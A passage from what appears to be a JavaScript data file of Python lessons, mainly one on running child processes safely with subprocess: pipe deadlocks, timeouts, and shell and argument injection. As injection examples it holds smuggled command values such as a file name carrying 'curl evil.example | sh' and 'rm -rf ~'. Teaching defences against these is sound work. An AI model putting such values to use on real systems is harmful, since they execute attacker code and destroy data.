  cheat: ["Never `open(p, \"w\")` on something valuable: it is empty before the new content exists.","Pattern: temporary file in `path.parent` → `flush` → `os.fsync` → close → `os.replace(tmp, path)`; delete tmp on error.","`os.replace` overwrites on every system; over the border of a file system it fails with an `OSError`.","Short-lived: `with TemporaryDirectory() as d:`; for other programs `NamedTemporaryFile(delete_on_close=False)` (3.12).","Never `mktemp` or fixed names in `/tmp`: gap for collisions and links.","Lost update: read, change, write needs a lock or a version number.","Lock: `open(p, \"x\")` is simple but stays behind; `fcntl.flock`, `msvcrt.locking` or `filelock` end with the process.","Lock a file of its own (`state.json.lock`), never the one that is replaced. Several writers: SQLite."],
}),
/* == end atomic-temp-files == */
/* == subprocess-deep == */
'subprocess-deep': lesson({
  min: 32,
  learn: ["Start programs with run() and react to failures","Explain and avoid the deadlock with full pipes","Prevent shell injection and argument injection","Set time limits and really end what was started","Process the output while the program is still running","Connect programs without a shell"],
  met: ["Input", "Operation", "Result"],
  boxes: [["py","Your program","code","parent process"],["pipe","Pipe","layers","64 KiB on Linux"],["child","Child process","gear","git, ffmpeg"],["sh","Shell","bolt","interprets text"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "It just hangs", h: "Why does keep stand still at 64 KB?", 
      p: ["`keep` is to convert videos with `ffmpeg` and to save Git folders with `git bundle`. The first version uses `os.system(\"ffmpeg -i \" + name)`. With `my holiday.mp4` it reports “my: no such file”. With a file called `a; rm -rf ~` something far worse would happen. The second version uses `subprocess.Popen` with `stdout=PIPE` and `wait()`. In the test it runs. With a long video the program stands still for ever, without an error, at 0 % CPU.",
          "Starting other programs looks like one line. In truth two processes are working at the same time that are connected by pipes with limited space, and between them sits perhaps a shell that has its own opinion about blanks and semicolons. In this lesson we learn the one function that is right in nine out of ten cases, `subprocess.run`, and the few rules for the tenth: when to use `Popen`, how to read along, and how to end a child that does not want to stop."],
      c: ["key","Almost always: subprocess.run with a list, check, a time limit, and captured output."], bad: ["pipe"], o: {"mem":{"l":"It just hangs","c":["Popen(…, stdout=PIPE), then wait()","the child writes more than 64 KiB","both wait for each other"],"hl":[2]}},
      f: [["pipe","mem","bad","the child writes more than 64 KiB"]], note: "subprocess.run([\"ffmpeg\", \"-i\", name, out], check=True, timeout=3600)", m: ["Popen(…, stdout=PIPE), then wait()","the child writes more than 64 KiB","both wait for each other"] },
    { tag: "CONCEPT", n: "run", h: "What does a good call look like?", 
      p: ["`subprocess.run(args)` starts a program, waits for its end and returns a `CompletedProcess`. The first argument is a list: the program and each argument as an element of its own. So nobody has to split anything, and `my holiday.mp4` stays one argument. With `capture_output=True` you get `stdout` and `stderr`, as `bytes`; with `encoding=\"utf-8\"` as `str`. Without it the child writes directly to your terminal. `cwd=` sets the folder and `env=` the environment variables.",
          "Whether it went well is told by `returncode`: 0 is good, everything else is an error whose meaning the program determines itself. On Linux a negative number means: ended by a signal, `-9` for example by `kill -9`. And here lies the most frequent mistake: `run` raises no exception when the program fails. Your code goes on as if everything were done. So write `check=True` whenever you do not look at `returncode` yourself. Then there is a `CalledProcessError`."],
      c: ["key","A list, not a text. And check=True, otherwise a failure stays unnoticed."], on: ["py"], o: {"mem":{"l":"run","c":["run([\"git\", \"bundle\", …]) without check","returncode 128","the program goes on, no backup exists"],"hl":[2]}},
      f: [["py","mem","good","returncode 128"]], note: "r = subprocess.run([\"git\", \"rev-parse\", \"HEAD\"], check=True, capture_output=True, encoding=\"utf-8\")", m: ["run([\"git\", \"bundle\", …]) without check","returncode 128","the program goes on, no backup exists"],
      table: [["Parameter","What for"],["`check=True`","exception if returncode is not 0"],["`capture_output=True`","`r.stdout` and `r.stderr`"],["`encoding=\"utf-8\"`","`str` instead of `bytes`"],["`timeout=60`","`TimeoutExpired`, the child is killed"],["`input=…`","goes to the standard input"]] },
    { tag: "CONCEPT", n: "Three errors", h: "What can go wrong, and how do I notice?", 
      p: ["There are three different exceptions, and each means something different. `FileNotFoundError`: the program does not exist or is not in the `PATH`, nothing was started. On Linux it also comes when the folder in `cwd` is missing, read the message carefully. `CalledProcessError`, only with `check=True`: it ran and reported an error; `e.returncode`, `e.stderr` say more. `TimeoutExpired`: it took too long and was killed; `e.stdout` holds what had arrived until then.",
          "The text of a `CalledProcessError` contains the command and the number, but not what stands in `stderr`. In the log you then find “returned non-zero exit status 128” and no reason. So catch it at one place and pass the last lines of `stderr` on with it. And check early: `shutil.which(\"ffmpeg\")` returns the path or `None`. If `keep` asks for it at the start, the user learns it at once and not after two hours at file 4,000."],
      c: ["key","Not found, failed, too slow: three exceptions. Always take stderr along in the message."], on: ["child"], o: {"mem":{"l":"Three errors","c":["git exits with 128","CalledProcessError","the reason stands only in e.stderr"],"hl":[2]}},
      f: [["child","mem","good","CalledProcessError"]], note: "except subprocess.CalledProcessError as e: raise BackupError(e.stderr[-500:]) from e", m: ["git exits with 128","CalledProcessError","the reason stands only in e.stderr"] },
    { tag: "PROBLEM", n: "The shell", h: "What does shell=True do with a file name?", 
      p: ["With `shell=True` you pass a text, and `/bin/sh` or `cmd.exe` interprets it: blanks separate, `;` begins a new command, `$(…)` is executed, `*` replaced. If a part of the text comes from outside, the person outside can execute commands on your computer. `f\"convert {name}\"` with `name = \"a.png; curl evil.example | sh\"` is two programs. That is called shell injection and is one of the most serious holes there is. Filtering characters never works completely.",
          "The solution is not better quoting but no shell. In a list each element arrives unchanged at the program, no matter what is in it: `[\"convert\", name]` looks for a file with the strange name `a.png; curl …` and does not find it. If you really need a shell, on a remote computer through `ssh` for instance, use `shlex.quote(name)`; this is right for POSIX shells and not for `cmd.exe`. A special case on Windows: `.bat` files always run through `cmd`, so never give them foreign arguments."],
      c: ["key","No shell, no shell injection. A list hands over each argument unchanged."], bad: ["sh"], o: {"mem":{"l":"The shell","c":["f\"convert {name}\", shell=True","name contains “; rm -rf ~”","two commands instead of one"],"hl":[2]}},
      f: [["sh","mem","bad","name contains “; rm -rf ~”"]], note: "subprocess.run([\"convert\", name, out])   ← name is only a name", m: ["f\"convert {name}\", shell=True","name contains “; rm -rf ~”","two commands instead of one"] },
    { tag: "PROBLEM", n: "A name like an option", h: "Is a list then safe?", 
      p: ["Almost. The shell is out of it, but the program still interprets its arguments. A file called `--output=/etc/cron.d/x` or `-rf` is an option for many programs. `git clone` with an address `--upload-pack=…` executed foreign commands for years, although everything was passed as a list. This is called argument injection. It is rarer than shell injection, and many overlook it because they consider themselves safe with the list.",
          "Two remedies. Most programs know `--`: whatever comes after it is no option. `[\"rm\", \"--\", name]`, `[\"git\", \"log\", \"--\", path]`. And paths can always be written in such a way that they do not begin with a minus: make them absolute, `str(path.resolve())`, or put `./` in front. For everything that is not a path, a branch, an address, a format, check against a list of what is allowed, instead of guessing what is dangerous. In addition remember that `ffmpeg` and others also open addresses, `http://…`, where you expect a file."],
      c: ["warn","A list protects against the shell, not against options. Put -- before foreign names."], bad: ["child"], o: {"mem":{"l":"A name like an option","c":["name = \"--output=/etc/x\"","[\"tool\", name]","the tool takes it as an option"],"hl":[2]}},
      f: [["child","mem","bad","[\"tool\", name]"]], note: "[\"tool\", \"--\", name]   or   [\"tool\", str(path.resolve())]", m: ["name = \"--output=/etc/x\"","[\"tool\", name]","the tool takes it as an option"] },
    { tag: "THEORY", n: "The full pipe", h: "Why do both wait for ever?", 
      p: ["A pipe is a buffer in the operating system, on Linux 64 KiB. If the child writes more than fits in, its `write` waits until somebody reads. Your program calls `p.wait()` and waits for the child to end. It does not end, because it is waiting for you to read. Nobody does anything wrong, and both stand still. With little output it works, so it passes each test, and it hangs with the first big video. That is our SETUP.",
          "The same trap comes in a second form: you read `stdout` to the end first and then `stderr`. If the child fills `stderr` in the meantime, it waits, and `stdout` never ends. And in a third one: you write a lot to `stdin` without reading the answer. The solution is always the same: serve all pipes at the same time. `communicate()` does exactly that, with threads or `select`, and `run` calls it for you. Whoever stays with `run` never sees this deadlock."],
      c: ["key","Never wait() with a PIPE. communicate() or run() read all pipes at the same time."], bad: ["pipe"], o: {"mem":{"l":"The full pipe","c":["child writes 70 KB, parent calls wait()","pipe full at 64 KB","the child waits for the parent, the parent for the child"],"hl":[2]}},
      f: [["pipe","mem","bad","pipe full at 64 KB"]], note: "out, err = p.communicate(timeout=60)", m: ["child writes 70 KB, parent calls wait()","pipe full at 64 KB","the child waits for the parent, the parent for the child"] },
    { tag: "CONCEPT", n: "Where the output goes", h: "Memory, file or nowhere?", 
      p: ["`capture_output=True` keeps everything in memory. For `git rev-parse` that is perfect, for a program that writes 5 GB it is not. If you want a file, hand it over directly: `stdout=open(\"dump.sql\", \"wb\")`. The child then writes into the file itself, without a pipe and without your program having to touch a single byte. If you do not need it, take `subprocess.DEVNULL`. And `stderr=subprocess.STDOUT` puts both into one stream, in the right order, as in a terminal.",
          "Do not forget `stdin`. If you say nothing, the child inherits yours. If it asks a question, “overwrite? [y/N]”, in a scheduled job it waits for ever for an answer. `stdin=subprocess.DEVNULL` lets it see the end at once. Many programs also have a switch for this, `ffmpeg -nostdin`, `git` with `GIT_TERMINAL_PROMPT=0`. And be careful: many programs write their progress to `stderr`, so text there is not a sign of an error. Only `returncode` counts."],
      c: ["key","Large output directly into a file. And stdin=DEVNULL if nobody is there to answer."], on: ["pipe"], o: {"mem":{"l":"Where the output goes","c":["pg_dump writes 5 GB","stdout=file","not a byte through Python"],"hl":[2]}},
      f: [["pipe","mem","good","stdout=file"]], note: "with open(\"dump.sql\", \"wb\") as f: run([\"pg_dump\", db], stdout=f, check=True)", m: ["pg_dump writes 5 GB","stdout=file","not a byte through Python"] },
    { tag: "SOLUTION", n: "Reading along", h: "How do I show the progress?", 
      p: ["`run` returns only at the end. If `keep` is to show how far `ffmpeg` is, you need `Popen`: it starts and returns at once. `with Popen(cmd, stdout=PIPE, stderr=STDOUT, encoding=\"utf-8\") as p:` and then `for line in p.stdout:` line by line, as soon as it arrives. Since only one pipe exists and you read it to the end, there is no deadlock. After the loop call `p.wait()` and check `p.returncode`, `with` does not check for you.",
          "“It arrives only at the end, all at once.” That is the buffer of the child: when writing into a pipe most programs collect some kilobytes instead of a line. You cannot change that from outside. Python children get `-u` or `PYTHONUNBUFFERED=1`, `grep` knows `--line-buffered`, for others on Linux `stdbuf -oL` sometimes helps. If you need both streams separately and live, you need a thread for each or `asyncio.create_subprocess_exec`, which fits well when many children are running."],
      c: ["key","Popen, one pipe, read line by line, then check returncode yourself."], on: ["py"], o: {"mem":{"l":"Reading along","c":["ffmpeg runs for 20 minutes","for line in p.stdout","the progress live"],"hl":[2]}},
      f: [["py","mem","good","for line in p.stdout"]], note: "with Popen(cmd, stdout=PIPE, stderr=STDOUT, encoding=\"utf-8\") as p: …", m: ["ffmpeg runs for 20 minutes","for line in p.stdout","the progress live"] },
    { tag: "PROBLEM", n: "Time limit", h: "Is it really gone after the timeout?", 
      p: ["`timeout=60` in `run`: after 60 seconds the child is killed and `TimeoutExpired` raised. That hits only the child itself. If it has started others, a shell its commands, `npm` a `node`, they go on running. And worse: they still hold your pipe open, and `run` waits for its end after the killing. So a `timeout=5` can last an hour. With `shell=True` this is the normal case: you kill the shell, not the program.",
          "On Linux you start the child in a group of its own: `process_group=0`, since 3.11, or `start_new_session=True`. Then `os.killpg(p.pid, signal.SIGTERM)` hits all of them. On Windows there are job objects for this, or the package `psutil`, which goes through the children. And be polite: first `terminate()`, so that the program can clean up, wait a few seconds, only then `kill()`. On Windows `terminate` is the same as `kill`, there is no polite variant there."],
      c: ["key","timeout kills only the direct child. For the grandchildren you need a process group."], bad: ["child"], o: {"mem":{"l":"Time limit","c":["run(\"npm start\", shell=True, timeout=5)","the shell dies, node lives","the pipe stays open, run waits"],"hl":[2]}},
      f: [["child","mem","bad","the shell dies, node lives"]], note: "p = Popen(cmd, process_group=0); os.killpg(p.pid, signal.SIGTERM)", m: ["run(\"npm start\", shell=True, timeout=5)","the shell dies, node lives","the pipe stays open, run waits"] },
    { tag: "TRADE-OFF", n: "Program or library", h: "Do I need a child process at all?", 
      p: ["Much of what stands in shell scripts can be done by Python itself: `cp` is `shutil.copy2`, `find` is `rglob`, `mkdir -p` is `mkdir(parents=True)`, `curl` is `httpx`, `tar` is `tarfile`, `ls | wc -l` is `len(list(…))`. These run on every system, give real exceptions instead of numbers, and need no quoting. Starting a process costs some milliseconds, on Windows more, for each of 10,000 files that adds up. Before calling something in a loop, see whether it takes many files at once.",
          "A child process is right when the program is the best at something, `ffmpeg`, `git`, `pg_dump`, when it is to be separated from you, because it may crash or needs a lot of memory, or when it is written in another language. Then read its machine-readable output, `git status --porcelain`, `ffprobe -of json`, not the pretty one for people: this changes with the version and the language of the system. `env={**os.environ, \"LC_ALL\": \"C\"}` at least makes the messages English."],
      c: ["key","First the standard library, then a program with machine-readable output."], on: ["child"], o: {"mem":{"l":"Program or library","c":["subprocess.run([\"cp\", a, b])","shutil.copy2(a, b)","runs on Windows, with real exceptions"],"hl":[2]}},
      f: [["child","mem","good","shutil.copy2(a, b)"]], note: "json.loads(run([\"ffprobe\", \"-of\", \"json\", …]).stdout)", m: ["subprocess.run([\"cp\", a, b])","shutil.copy2(a, b)","runs on Windows, with real exceptions"] },
    { tag: "CASE", n: "One place for it", h: "What does the helper in keep look like?", 
      p: ["In `keep` nobody calls `subprocess` directly. There is a function `sh(*args, timeout=…)`, and it holds all the decisions: a list, no shell, `stdin` closed, output captured, `encoding=\"utf-8\", errors=\"replace\"`, a time limit that everybody has to think about, and an exception of our own with the command, the number and the last lines of `stderr`. It writes each command with its duration into the log, with `shlex.join(args)`, so that you can copy it into a terminal and try it.",
          "Two things it hides. Secrets: passwords do not belong in the arguments, since everybody on the computer can see them with `ps`. They go through `env` or `stdin`, and the log shows a star. And tests: the function gets passed in, so tests pass a fake that notes the commands and returns prepared answers. One or two tests use the real `git`, since a fake does not know what `git` really does. All the traps of this lesson are now in one place of 25 lines."],
      c: ["key","One function for all calls: list, time limit, stderr in the message, log, no secrets."], on: ["py"], o: {"mem":{"l":"One place for it","c":["30 calls spread over the code","one function sh()","each rule stands once"],"hl":[2]}},
      f: [["py","mem","good","one function sh()"]], note: "head = sh(\"git\", \"rev-parse\", \"HEAD\", cwd=repo, timeout=10).strip()", m: ["30 calls spread over the code","one function sh()","each rule stands once"] },
    { tag: "INTERVIEW", n: "Safe calls", h: "“What is wrong with shell=True?”", 
      p: ["Show the mechanism: the text is interpreted by a shell, a foreign part can contain `;`, `$(…)` or `|`, and that is code of the attacker. With a list there is no shell. Then go one further, few do: the program still interprets options, so `--` before foreign names. And mention the honest exceptions: a fixed text without foreign parts with pipes may use the shell, `set -o pipefail` with it, otherwise only the last program counts.",
          "Follow-ups: “Your program hangs in `wait()`, why?” The full pipe, `communicate`. “After the timeout the process is still running?” Grandchildren, process group. “How do you connect two programs?” Two `Popen`, the `stdout` of the first is the `stdin` of the second, and close your own end of it so that the first notices when the second stops. “run or Popen?” `run`, until you want to read along or run several at once. “How do you hand over a password?” Not in the arguments."],
      c: ["key","Shell injection, full pipe, grandchildren: tell each one as a small story."], on: ["sh"], o: {"mem":{"l":"Safe calls","c":["“shell=True?”","foreign text becomes code","a list, and -- before names"],"hl":[2]}},
      f: [["sh","mem","good","foreign text becomes code"]], note: "p1.stdout.close()   # otherwise p1 never learns that p2 has stopped", m: ["“shell=True?”","foreign text becomes code","a list, and -- before names"] },
    { tag: "RECAP", n: "The rules", h: "What do you take along?", 
      p: ["For almost every call you take `subprocess.run` with a list, `check=True`, `timeout`, and `capture_output` for small output. Large output goes directly into a file. `shell=True` with foreign text never, and before foreign names a `--`. If you want to read along, take `Popen` with a single pipe, and check the number at the end yourself.",
          "Two processes with a pipe between them can wait for each other for ever, so never `wait()` with a `PIPE`. A time limit hits only the direct child. And before starting a program ask whether Python can do it itself. `keep` now starts others cleanly. But others also end `keep`: Ctrl+C, a restart of the server, a stop in Docker. How it says goodbye properly then is the next lesson."],
      c: ["key","run, list, check, timeout. With that you avoid nine out of ten problems."], on: ["py"], o: {"mem":{"l":"The rules","c":["os.system(\"ffmpeg -i \" + name)","run([…], check=True, timeout=…)","safe, limited, with a reason"],"hl":[2]}},
      f: [["py","mem","good","run([…], check=True, timeout=…)"]], note: "subprocess.run([...], check=True, timeout=60, stdin=DEVNULL)", m: ["os.system(\"ffmpeg -i \" + name)","run([…], check=True, timeout=…)","safe, limited, with a reason"],
      table: [["Symptom","Cause and remedy"],["hangs in `wait()`","full pipe: `communicate`, `run`"],["hangs in a scheduled job","asks a question: `stdin=DEVNULL`"],["failure unnoticed","`check=True`"],["works except with blanks","a list instead of text"],["lives on after the timeout","grandchildren: process group"],["output only at the end","buffer of the child: `-u`"]] },
  ],
  code: { title: 'PYTHON', name: "run_it.py", local: "starts other programs", src: `# One place for all calls: list, time limit, closed stdin, the reason in the message
import shlex
import subprocess
import sys

class CommandError(Exception):
    pass

def sh(*args, timeout=10, **kw):
    try:
        r = subprocess.run(args, check=True, timeout=timeout, capture_output=True, stdin=subprocess.DEVNULL,
                           encoding="utf-8", errors="replace", **kw)
    except FileNotFoundError:
        raise CommandError(f"not installed: {args[0]}") from None
    except subprocess.TimeoutExpired:
        raise CommandError(f"longer than {timeout} s") from None
    except subprocess.CalledProcessError as e:
        reason = e.stderr.strip().splitlines()[-1:] or ["no message"]
        raise CommandError(f"exit {e.returncode}: {reason[0]}") from e
    return r.stdout

py = sys.executable                                  # a program that surely exists here
show = "import sys; print(sys.argv[1:])"
print(sh(py, "-c", show, "my holiday.mp4", "a; rm -rf ~", "$(whoami)", "*").strip())

for args in (["no-such-program"],
             [py, "-c", "import sys; sys.exit('disk full')"],
             [py, "-c", "print(input('overwrite? '))"],
             [py, "-c", "import time; time.sleep(60)"]):
    try:
        sh(*args, timeout=5 if "sleep" not in args[-1] else 1)
    except CommandError as e:
        print("CommandError:", e)

name = "a.png; curl evil.example | sh"
print("in a shell :", f"convert {name}", "  <- three programs")
print("quoted     :", shlex.join(["convert", name]))
print("split      :", shlex.split("ffmpeg -i 'my holiday.mp4' out.webm"))`, out: `['my holiday.mp4', 'a; rm -rf ~', '$(whoami)', '*']
CommandError: not installed: no-such-program
CommandError: exit 1: disk full
CommandError: exit 1: EOFError: EOF when reading a line
CommandError: longer than 1 s
in a shell : convert a.png; curl evil.example | sh   <- three programs
quoted     : convert 'a.png; curl evil.example | sh'
split      : ['ffmpeg', '-i', 'my holiday.mp4', 'out.webm']
` },
  codes: [{ title: 'PYTHON', name: "pipes.py", local: "starts other programs", src: `# The full pipe, reading along, and two programs in a row
import subprocess
import sys
from subprocess import PIPE, STDOUT, Popen, TimeoutExpired

py = sys.executable
big = [py, "-c", "import sys; sys.stdout.write('x' * 300_000)"]

p = Popen(big, stdout=PIPE)
try:
    p.wait(timeout=2)                               # wrong: nobody reads the pipe
    print("finished")
except TimeoutExpired:
    print("wait(): both are waiting for each other")
out, _ = p.communicate()                            # reads, and the child can go on
print("communicate():", len(out), "bytes, exit", p.returncode)

child = """
import sys
for i in range(1, 4):
    print(f"frame {i} of 3")
print("warning: no sound", file=sys.stderr)
sys.exit(3)
"""
with Popen([py, "-u", "-c", child], stdout=PIPE, stderr=STDOUT, encoding="utf-8") as p:
    for line in p.stdout:                           # one pipe, read to the end: no deadlock
        print("live |", line.strip())
print("check yourself:", p.returncode)

# like  numbers | only_even  in a shell, but without one
first = Popen([py, "-c", "for i in range(10): print(i)"], stdout=PIPE)
second = Popen([py, "-c", "import sys\\nfor l in sys.stdin:\\n  if int(l) % 2 == 0: print(l.strip(), end=' ')"],
               stdin=first.stdout, stdout=PIPE, encoding="utf-8")
first.stdout.close()                                # so that the first one learns when the second one stops
print("pipeline:", second.communicate()[0], "| exits", first.wait(), second.returncode)

r = subprocess.run([py, "-c", "import sys; print(sys.stdin.read().upper())"], input="through stdin", capture_output=True, encoding="utf-8")
print(r.stdout.strip())`, out: `wait(): both are waiting for each other
communicate(): 300000 bytes, exit 0
live | frame 1 of 3
live | frame 2 of 3
live | frame 3 of 3
live | warning: no sound
check yourself: 3
pipeline: 0 2 4 6 8  | exits 0 0
THROUGH STDIN
` }],
  quiz: [["`Popen(cmd, stdout=PIPE)` and then `p.wait()` hangs. Why?",["The child waits for a signal","The pipe is full, the child waits for a reader","The command was not found"],1,"The parent waits for the end, the child for space. communicate() reads meanwhile."],["What protects against shell injection?",["Removing semicolons from the name","Upper case letters","Passing a list without a shell"],2,"Then no shell interprets the text. Before foreign names put -- in addition."],["`run([...])` without `check`: the program fails. What happens?",["Nothing, only returncode tells you","CalledProcessError","It is started again"],0,"The code goes on as if everything had been done. So check=True."]],
  cheat: ["Standard: `run([prog, arg, …], check=True, timeout=60, capture_output=True, encoding=\"utf-8\", stdin=DEVNULL)`.","Exceptions: `FileNotFoundError` (is missing) · `CalledProcessError` (failed, look at `e.stderr`) · `TimeoutExpired`.","Never `shell=True` with foreign text; before foreign names `--`; `shlex.quote` only for POSIX shells.","Pipe: 64 KiB on Linux; never `wait()` with `PIPE`, but `communicate()`.","Large output: `stdout=file`; not needed: `DEVNULL`; both together: `stderr=STDOUT`.","Live: `with Popen(…, stdout=PIPE, stderr=STDOUT) as p: for line in p.stdout`, then `p.returncode`; child with `-u`.","Timeout hits only the direct child: `process_group=0` and `os.killpg`; first `terminate`, then `kill`.","No secrets in the arguments (`ps` shows them); machine-readable output: `--porcelain`, `-of json`."],
}),
/* == end subprocess-deep == */
};
